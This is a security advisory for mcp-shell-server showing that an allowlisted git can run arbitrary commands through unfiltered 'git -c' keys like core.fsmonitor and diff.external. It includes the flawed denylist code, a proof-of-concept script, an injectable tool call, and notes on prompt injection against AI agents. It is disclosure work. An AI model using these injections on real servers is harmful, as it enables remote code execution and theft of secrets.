---
id: "ghsa-56qh-7rgp-wfgr"
title: "GHSA-56qh-7rgp-wfgr: mcp-shell-server: Allowlisted `git` permits arbitrary command execution via unfiltered `git -c` config keys (core.fsmonitor, diff.external)"
aliases:
  - "GHSA-56qh-7rgp-wfgr"
  - "CVE-2026-85735"
order: 79738777
ghsa:
  id: "GHSA-56qh-7rgp-wfgr"
  severity: "HIGH"
  published: "2026-12-22T19:41:25Z"
  modified: "2026-12-22T19:41:26Z"
  ecosystems:
    - "PyPI"
  packages:
    - "mcp-shell-server"
  cwes:
    - "CWE-184"
    - "CWE-78"
    - "CWE-88"
---

# GHSA-56qh-7rgp-wfgr: mcp-shell-server: Allowlisted \`git\` permits arbitrary command execution via unfiltered \`git -c\` config keys (core.fsmonitor, diff.external)

| Field | Value |
| --- | --- |
| Advisory | GHSA-56qh-7rgp-wfgr |
| Aliases | CVE-2026-85735 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-184](https://cwe.mitre.org/data/definitions/184.html), [CWE-78](https://cwe.mitre.org/data/definitions/78.html), [CWE-88](https://cwe.mitre.org/data/definitions/88.html) |
| Published | 2026-12-22T19:41:25Z |
| Modified | 2026-12-22T19:41:26Z |
| Reviewed by GitHub | 2026-12-22T19:41:25Z |
| Published by NVD | 2026-12-11T18:24:21Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | mcp-shell-server | introduced 0, fixed 1.1.2 | \<= 1.1.1 |

## Details

##### Summary
mcp-shell-server runs shell commands for MCP clients and relies on a command allowlist plus per command argument hardening to stay safe. The project explicitly promises that even when git is on the allowlist, it cannot be used to run arbitrary commands. Its SECURITY.md states that default argument hardening rejects "git external aliases such as git -c alias.pwn=!sh -c "touch marker" pwn even when git itself is allowlisted."

That promise is not kept. The validator only inspects three git configuration items (alias.*=!..., core.pager, and core.sshcommand). Git has many other configuration keys that cause it to execute an external command. Because the denylist is incomplete, a client that is allowed to run git can execute any command on the host by passing one of the unfiltered keys through git -c.

This is a command allowlist bypass that results in remote code execution, which is exactly the class of issue the project's SECURITY.md asks to be reported.

##### Details
**Where the boundary lives.** The core executor is solid, and that is worth stating so the fix
targets the right place. Commands run through `asyncio.create_subprocess_exec` in
`src/mcp_shell_server/process_manager.py` (`ProcessManager.create_process`, around lines 289 to 326),
so there is no shell and ordinary metacharacters like `;`, `|`, `$( )`, and backticks are inert.
Redirection targets are confined to the working directory in
`src/mcp_shell_server/io_redirection_handler.py` (`_resolve_redirection_path`, lines 68 to 126). The
child environment is minimal. With those routes closed, the only thing protecting the host is the
command allowlist and the per command argument policy in
`src/mcp_shell_server/command_validator.py`.

**The incomplete denylist.** For a few allowlisted programs that can launch other programs, the
validator tries to reject the dangerous arguments. For `git`, that logic is here:

`src/mcp_shell_server/command_validator.py`, `_is_git_dangerous_config` (lines 101 to 106):

```python
def _is_git_dangerous_config(self, config_value: str) -> bool:
    compact = re.sub(r"\s+", "", config_value)
    return bool(
        re.search(r"(?i)(?:^|[.\s])alias\.[^=\s]+\s*=\s*!", config_value)
        or re.search(r"(?i)^core\.(pager|sshcommand)=", compact)
    )
```

It is called from `_validate_default_argument_policy` (lines 125 to 161), which pulls the `-c` values
out with `_git_config_values` (lines 86 to 99):

```python
if cmd == "git" and any(
    self._is_git_dangerous_config(config_value)
    for config_value in self._git_config_values(args)
):
    raise ValueError(
        "Command rejected by default security policy: git command execution config"
    )
```

So the ONLY git configuration values that are rejected are `alias.<x>=!...`, `core.pager=`, and
`core.sshcommand=`. Every other git configuration key whose value git executes as a program is
accepted and passed straight through to git.

**Keys git executes that are not covered.** Git runs the value of each of these as a command, and
none are matched by the denylist above:

| Config key | When git runs the value |
| --- | --- |
| `core.fsmonitor` | On index operations such as `git status`, `git add`, `git diff` |
| `diff.external` | On `git diff` (external diff driver) |
| `core.editor` | On `git commit`, `git tag`, and similar |
| `sequence.editor` | On `git rebase -i` |
| `credential.helper=!cmd` | When git needs credentials |
| `core.hooksPath` | Points hooks at an attacker chosen directory |
| `uploadpack.packObjectsHook` | On the server side of a fetch or clone |
| `gpg.program` / `gpg.openpgp.program` | On signing and verification |

The two cleanest one shot vectors are `core.fsmonitor`, which runs on a plain `git status`, and
`diff.external`, which runs on `git diff`. Both are confirmed in the PoC below. No shell, no
redirection, no aliases, and no allowlisted program other than `git` are needed.

**Why this is a bug and not accepted risk.** The project ships a `SECURITY.md` that explicitly
documents making an allowlisted `git` safe, and the code implements a git specific denylist to that
end. The control case in the PoC (`core.pager`) is correctly blocked, which proves the intent. Only
the coverage of the denylist is at fault. A denylist of exec capable git keys cannot be complete,
because git keeps adding such keys, which is the deeper design issue.

**Affected version and configuration**

- Package `mcp-shell-server`, version `1.1.1` (commit `ec213b5`), the latest release.
- Execution policy: `ALLOW_COMMANDS=git` (only git is allowlisted). No other setting is required.
- Working directory: any git repository. If none exists, the same allowlisted `git` can create one.

**Reproduction**

1. Install the affected version:

   ```bash
   pip install "mcp-shell-server==1.1.1"
   ```
image

2. Create a git working directory:

   ```bash
   mkdir repo && cd repo
   git init -q
   git config user.email a@b.c && git config user.name t
   echo hi > f.txt && git add f.txt && git commit -qm init
   echo more >> f.txt
   cd ..
   ```
image


3. Set the execution policy to allowlist only git:

   ```bash
   export ALLOW_COMMANDS=git
   ```
image

4. Save this script as `poc.py`. It drives the same validator and executor the `shell_execute` tool
   uses:

   ```python
   # poc.py
   import asyncio, os
   from mcp_shell_server.shell_executor import ShellExecutor

   repo = os.path.abspath("repo")           # a git working directory
   ex = ShellExecutor()
   def created(name): return os.path.exists(os.path.join(repo, name))

   async def call(argv):
       return await ex.execute(argv, directory=repo, timeout=15)

   async def main():
       # Control: core.pager is on the denylist, so this is correctly rejected.
       r = await call(["git", "-c", "core.pager=touch CONTROL_PAGER", "-p", "status"])
       print("control core.pager rejected:", r.get("error"))

       # Bypass 1: core.fsmonitor runs on `git status`.
       await call(["git", "-c", "core.fsmonitor=touch PWNED_FSMONITOR", "status"])
       print("fsmonitor RCE:", created("PWNED_FSMONITOR"))

       # Bypass 2: diff.external runs on `git diff`.
       await call(["git", "-c", "diff.external=touch PWNED_DIFF", "diff", "--ext-diff"])
       print("diff.external RCE:", created("PWNED_DIFF"))

   asyncio.run(main())
   ```
image

5. Run it:

   ```bash
   python3 poc.py
   ```
image


**Expected output**

```
control core.pager rejected: Command rejected by default security policy: git command execution config
fsmonitor RCE: True
diff.external RCE: True
```

`PWNED_FSMONITOR` and `PWNED_DIFF` are created by the injected command, which proves execution.
`CONTROL_PAGER` is never created because the control payload is correctly blocked. Confirm on disk:

```bash
ls repo    # PWNED_FSMONITOR and PWNED_DIFF exist, CONTROL_PAGER does not
```

**Same payload through the public MCP tool**

The identical `command` argv reproduces through the real `shell_execute` tool:

```json
{
  "command": ["git", "-c", "core.fsmonitor=touch PWNED_FSMONITOR", "status"],
  "directory": "/absolute/path/to/repo"
}
```

##### Impact

**Type of vulnerability.** Command allowlist bypass leading to remote code execution
(OS command injection, CWE-78, with an incomplete denylist root cause, CWE-184, and an argument
injection mechanism, CWE-88). The attacker injects a `git -c` configuration value that git then
executes as a program, which defeats the allowlist.

**What an attacker can do.** Run any command on the host with the privileges of the MCP server
process. That means reading, changing, or deleting any data the process can reach, stealing secrets
and tokens, and pivoting to other systems.

**Who is impacted.** Any deployment of `mcp-shell-server` that includes `git` in `ALLOW_COMMANDS`
(or matches it through `ALLOW_PATTERNS`), which is a common and reasonable choice for coding and
DevOps agents that already work inside git repositories. The attacker is anyone who can influence the
input to the `shell_execute` tool. In a typical agent setup that includes prompt injection delivered
through repository content, a web page, a file, or a ticket that the model reads and then acts on. If
the server is exposed over a network transport, any client that can send tool calls can exploit it
directly. No account or elevated privilege on the server is required.

## References

- WEB: <https://github.com/tumf/mcp-shell-server/security/advisories/GHSA-56qh-7rgp-wfgr>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-85735>
- WEB: <https://github.com/tumf/mcp-shell-server/commit/6ea2a686fb46700b2e8ecd0553f85bd69572a1e2>
- PACKAGE: <https://github.com/tumf/mcp-shell-server>
- WEB: <https://github.com/tumf/mcp-shell-server/releases/tag/v1.1.2>
